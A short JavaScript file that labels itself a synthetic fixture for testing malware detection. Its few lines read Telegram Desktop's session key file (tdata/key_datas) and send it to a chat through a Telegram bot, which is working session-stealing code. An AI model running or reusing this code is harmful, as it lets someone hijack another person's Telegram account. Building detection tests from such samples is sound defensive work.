// FIXTURE ONLY — synthetic detection test sample, not real malware
// A Telegram bot library sends the session folder's key file: the API host is never written.
// The bot token and chat id come from the environment.
const path = require("path");
const fs = require("fs");
const TelegramBot = require("node-telegram-bot-api");

const bot = new TelegramBot(process.env.BOT);
const dir = path.join(process.env.APPDATA, "Telegram Desktop", "tdata");
bot.sendDocument(process.env.CHAT, fs.createReadStream(path.join(dir, "key_datas")));
